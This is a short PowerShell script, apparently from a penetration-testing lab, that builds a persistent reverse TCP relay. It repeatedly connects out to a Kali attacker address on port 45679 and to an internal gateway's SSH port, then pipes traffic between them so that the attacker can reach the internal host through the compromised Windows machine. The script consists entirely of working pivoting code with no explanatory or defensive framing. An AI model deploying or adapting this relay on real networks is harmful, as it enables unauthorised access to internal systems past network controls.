param(
    [Parameter(Mandatory=$true)][string]$KaliVpnIp,
    [int]$ReversePort = 45679,
    [Parameter(Mandatory=$true)][string]$GatewayIp,
    [int]$GatewayPort = 22
)
$ErrorActionPreference = 'Stop'
$logPath = 'C:\Windows\Temp\sq10_reverse_relay.log'

while ($true) {
    $reverse = $null
    $gateway = $null
    try {
        $reverse = New-Object System.Net.Sockets.TcpClient
        $reverse.NoDelay = $true
        $reverse.Connect($KaliVpnIp, $ReversePort)

        $gateway = New-Object System.Net.Sockets.TcpClient
        $gateway.NoDelay = $true
        $gateway.Connect($GatewayIp, $GatewayPort)

        $reverseStream = $reverse.GetStream()
        $gatewayStream = $gateway.GetStream()
        $outbound = $reverseStream.CopyToAsync($gatewayStream)
        $inbound = $gatewayStream.CopyToAsync($reverseStream)
        [System.Threading.Tasks.Task]::WaitAny([System.Threading.Tasks.Task[]]@($outbound, $inbound)) | Out-Null
    }
    catch {
        [System.IO.File]::AppendAllText($logPath, (Get-Date).ToString('o') + ' ' + $_.Exception.Message + [Environment]::NewLine)
    }
    finally {
        if ($gateway) { $gateway.Close() }
        if ($reverse) { $reverse.Close() }
    }
    Start-Sleep -Milliseconds 250
}
